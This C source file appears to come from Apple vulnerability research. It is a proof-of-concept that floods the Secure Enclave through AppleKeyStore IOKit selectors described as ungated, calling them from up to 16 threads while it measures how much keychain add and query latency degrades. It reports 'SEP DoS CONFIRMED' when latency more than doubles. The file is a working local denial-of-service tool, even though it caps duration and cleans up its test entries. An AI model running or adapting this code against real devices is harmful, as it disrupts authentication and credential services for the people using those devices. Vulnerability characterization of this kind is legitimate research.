// aks_sep_dos.c — SEP DoS characterization via AKS ungated selectors
// Tests impact of sustained SEP load on legitimate keychain/auth operations
// Phase 19.2 — apple-vuln-research
//
// Compile: clang -framework IOKit -framework CoreFoundation -framework Security aks_sep_dos.c -o aks_sep_dos

#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <signal.h>
#include <pthread.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include <Security/Security.h>

static volatile int g_running = 1;
static volatile uint64_t g_sep_calls = 0;
static volatile uint64_t g_sep_errors = 0;

static uint64_t time_us(void) {
    struct timeval tv; gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000 + tv.tv_usec;
}

static void sigint_handler(int sig) {
    (void)sig;
    g_running = 0;
}

// Thread that hammers SEP via ungated AKS selectors
typedef struct {
    int thread_id;
    uint32_t selector;
    io_connect_t conn;
    uint64_t total_calls;
    uint64_t total_time_us;
    uint64_t min_latency;
    uint64_t max_latency;
} worker_ctx_t;

static void *sep_hammer_thread(void *arg) {
    worker_ctx_t *ctx = (worker_ctx_t *)arg;
    ctx->total_calls = 0;
    ctx->total_time_us = 0;
    ctx->min_latency = UINT64_MAX;
    ctx->max_latency = 0;

    uint64_t s[2] = {1, 0};
    uint8_t struct_in[132] = {0}; // AKS struct size

    while (g_running) {
        uint64_t t0 = time_us();
        kern_return_t kr = IOConnectCallMethod(ctx->conn, ctx->selector,
            s, 1, struct_in, 132, NULL, NULL, NULL, NULL);
        uint64_t dt = time_us() - t0;

        ctx->total_calls++;
        ctx->total_time_us += dt;
        if (dt < ctx->min_latency) ctx->min_latency = dt;
        if (dt > ctx->max_latency) ctx->max_latency = dt;

        if (kr != 0 && kr != 0xe00002f0) {
            __sync_add_and_fetch(&g_sep_errors, 1);
        }
        __sync_add_and_fetch(&g_sep_calls, 1);
    }
    return NULL;
}

// Measure Keychain operation latency (legitimate SEP workload)
static uint64_t measure_keychain_add(void) {
    CFMutableDictionaryRef attrs = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    CFDictionarySetValue(attrs, kSecClass, kSecClassGenericPassword);
    CFDictionarySetValue(attrs, kSecAttrService, CFSTR("aks-sep-dos-test"));

    // Unique account per call
    char acct[64];
    snprintf(acct, sizeof(acct), "test-%llu", time_us());
    CFStringRef acctStr = CFStringCreateWithCString(NULL, acct, kCFStringEncodingUTF8);
    CFDictionarySetValue(attrs, kSecAttrAccount, acctStr);

    uint8_t pw[] = "test-password-12345";
    CFDataRef pwData = CFDataCreate(NULL, pw, sizeof(pw));
    CFDictionarySetValue(attrs, kSecValueData, pwData);

    uint64_t t0 = time_us();
    OSStatus status = SecItemAdd(attrs, NULL);
    uint64_t dt = time_us() - t0;

    // Clean up
    if (status == errSecSuccess) {
        CFMutableDictionaryRef del = CFDictionaryCreateMutable(NULL, 0,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        CFDictionarySetValue(del, kSecClass, kSecClassGenericPassword);
        CFDictionarySetValue(del, kSecAttrService, CFSTR("aks-sep-dos-test"));
        CFDictionarySetValue(del, kSecAttrAccount, acctStr);
        SecItemDelete(del);
        CFRelease(del);
    }

    CFRelease(acctStr);
    CFRelease(pwData);
    CFRelease(attrs);

    return dt;
}

// Measure Keychain query latency
static uint64_t measure_keychain_query(void) {
    CFMutableDictionaryRef query = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    CFDictionarySetValue(query, kSecClass, kSecClassGenericPassword);
    CFDictionarySetValue(query, kSecAttrService, CFSTR("aks-sep-dos-test-nonexistent"));
    CFDictionarySetValue(query, kSecReturnData, kCFBooleanTrue);
    CFDictionarySetValue(query, kSecMatchLimit, kSecMatchLimitOne);

    uint64_t t0 = time_us();
    CFTypeRef result = NULL;
    SecItemCopyMatching(query, &result);
    uint64_t dt = time_us() - t0;

    if (result) CFRelease(result);
    CFRelease(query);
    return dt;
}

int main(int argc, char *argv[]) {
    signal(SIGINT, sigint_handler);

    int num_threads = 1;
    int duration_sec = 5;
    uint32_t target_sel = 17;

    if (argc > 1) num_threads = atoi(argv[1]);
    if (argc > 2) duration_sec = atoi(argv[2]);
    if (argc > 3) target_sel = atoi(argv[3]);

    if (num_threads < 1) num_threads = 1;
    if (num_threads > 16) num_threads = 16;
    if (duration_sec < 1) duration_sec = 1;
    if (duration_sec > 30) duration_sec = 30;

    printf("=== SEP DoS Characterization via AKS Ungated Selectors ===\n");
    printf("Phase 19.2 — apple-vuln-research\n\n");
    printf("Config: %d threads, %d sec duration, selector %u\n\n", num_threads, duration_sec, target_sel);

    // Step 1: Baseline keychain latency (no load)
    printf("--- Step 1: Baseline keychain latency (no SEP load) ---\n");
    uint64_t baseline_add[10], baseline_query[10];
    for (int i = 0; i < 10; i++) {
        baseline_add[i] = measure_keychain_add();
        baseline_query[i] = measure_keychain_query();
    }

    uint64_t sum_add = 0, sum_query = 0;
    for (int i = 0; i < 10; i++) { sum_add += baseline_add[i]; sum_query += baseline_query[i]; }
    uint64_t avg_add = sum_add / 10, avg_query = sum_query / 10;

    printf("  Keychain add:   avg=%llu us (range %llu-%llu us)\n",
        avg_add, baseline_add[0], baseline_add[9]);
    printf("  Keychain query: avg=%llu us (range %llu-%llu us)\n\n",
        avg_query, baseline_query[0], baseline_query[9]);

    // Step 2: Baseline AKS ungated selector rate (single thread)
    printf("--- Step 2: Baseline ungated selector rate (1 thread, 1 sec) ---\n");
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleKeyStore"));
    if (!svc) { printf("AppleKeyStore not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { printf("IOServiceOpen failed: 0x%x\n", kr); return 1; }

    uint64_t s[1] = {1};
    uint64_t t0 = time_us();
    int count = 0;
    uint64_t single_min = UINT64_MAX, single_max = 0, single_sum = 0;
    while (time_us() - t0 < 1000000) {
        uint64_t tt0 = time_us();
        IOConnectCallScalarMethod(conn, target_sel, s, 1, NULL, NULL);
        uint64_t dt = time_us() - tt0;
        single_sum += dt;
        if (dt < single_min) single_min = dt;
        if (dt > single_max) single_max = dt;
        count++;
    }
    uint64_t single_avg = single_sum / count;
    printf("  sel %u: %d calls/sec, avg=%llu us, min=%llu us, max=%llu us\n\n",
        target_sel, count, single_avg, single_min, single_max);

    // Step 3: Multi-threaded SEP load + keychain latency measurement
    printf("--- Step 3: SEP load (%d threads) + keychain latency ---\n", num_threads);
    printf("  Starting %d SEP hammer threads on sel %u...\n", num_threads, target_sel);

    // Open one connection per thread
    worker_ctx_t workers[16];
    pthread_t threads[16];

    for (int i = 0; i < num_threads; i++) {
        io_service_t s2 = IOServiceGetMatchingService(kIOMainPortDefault,
            IOServiceMatching("AppleKeyStore"));
        io_connect_t c;
        IOServiceOpen(s2, mach_task_self(), 0, &c);
        IOObjectRelease(s2);

        workers[i].thread_id = i;
        workers[i].selector = target_sel;
        workers[i].conn = c;
        pthread_create(&threads[i], NULL, sep_hammer_thread, &workers[i]);
    }

    // Let it spin up
    usleep(100000);

    printf("  SEP hammer running. Measuring keychain latency under load...\n\n");

    // Measure keychain latency periodically during SEP load
    uint64_t loaded_add[20], loaded_query[20];
    uint64_t sep_rate_samples[20];

    for (int i = 0; i < duration_sec * 2 && g_running; i++) {
        uint64_t prev_calls = g_sep_calls;
        loaded_add[i] = measure_keychain_add();
        loaded_query[i] = measure_keychain_query();
        sep_rate_samples[i] = (g_sep_calls - prev_calls);

        printf("  [%d.%ds] add=%4llu us  query=%4llu us  SEP_calls=%llu  total_SEP=%llu\n",
            i/2, (i%2)*5, loaded_add[i], loaded_query[i],
            sep_rate_samples[i], g_sep_calls);
        usleep(500000);
    }

    // Stop threads
    g_running = 0;
    for (int i = 0; i < num_threads; i++) {
        pthread_join(threads[i], NULL);
        IOServiceClose(workers[i].conn);
    }

    // Step 4: Post-load baseline
    printf("\n--- Step 4: Post-load keychain latency (SEP should recover) ---\n");
    usleep(500000); // let SEP settle

    uint64_t post_add[10], post_query[10];
    for (int i = 0; i < 10; i++) {
        post_add[i] = measure_keychain_add();
        post_query[i] = measure_keychain_query();
    }

    uint64_t sum_post_add = 0, sum_post_query = 0;
    for (int i = 0; i < 10; i++) { sum_post_add += post_add[i]; sum_post_query += post_query[i]; }

    printf("  Keychain add:   avg=%llu us\n", sum_post_add / 10);
    printf("  Keychain query: avg=%llu us\n\n", sum_post_query / 10);

    // Step 5: Summary
    printf("=== Summary ===\n\n");

    int n_loaded = duration_sec * 2;
    if (n_loaded > 20) n_loaded = 20;

    uint64_t sum_la = 0, sum_lq = 0;
    for (int i = 0; i < n_loaded; i++) { sum_la += loaded_add[i]; sum_lq += loaded_query[i]; }

    printf("  Baseline keychain add:    %llu us\n", avg_add);
    printf("  Under-load keychain add:  %llu us (%.1fx)\n",
        sum_la / n_loaded, (double)(sum_la / n_loaded) / avg_add);
    printf("  Post-load keychain add:   %llu us\n\n", sum_post_add / 10);

    printf("  Baseline keychain query:  %llu us\n", avg_query);
    printf("  Under-load keychain query:%llu us (%.1fx)\n",
        sum_lq / n_loaded, (double)(sum_lq / n_loaded) / avg_query);
    printf("  Post-load keychain query: %llu us\n\n", sum_post_query / 10);

    // Worker stats
    uint64_t total_worker_calls = 0;
    for (int i = 0; i < num_threads; i++) {
        total_worker_calls += workers[i].total_calls;
        printf("  Thread %d: %llu calls, avg=%llu us, min=%llu us, max=%llu us\n",
            i, workers[i].total_calls,
            workers[i].total_calls > 0 ? workers[i].total_time_us / workers[i].total_calls : 0,
            workers[i].min_latency, workers[i].max_latency);
    }
    printf("\n  Total SEP calls: %llu\n", total_worker_calls);
    printf("  SEP errors: %llu\n", g_sep_errors);

    double degradation_add = (double)(sum_la / n_loaded) / avg_add;
    double degradation_query = (double)(sum_lq / n_loaded) / avg_query;

    printf("\n  VERDICT: ");
    if (degradation_add > 2.0 || degradation_query > 2.0) {
        printf("SEP DoS CONFIRMED — keychain latency degraded %.1fx (add) / %.1fx (query)\n",
            degradation_add, degradation_query);
    } else if (degradation_add > 1.3 || degradation_query > 1.3) {
        printf("PARTIAL SEP impact — moderate latency increase %.1fx (add) / %.1fx (query)\n",
            degradation_add, degradation_query);
    } else {
        printf("SEP handles load well — minimal degradation %.1fx (add) / %.1fx (query)\n",
            degradation_add, degradation_query);
    }

    IOServiceClose(conn);
    return 0;
}
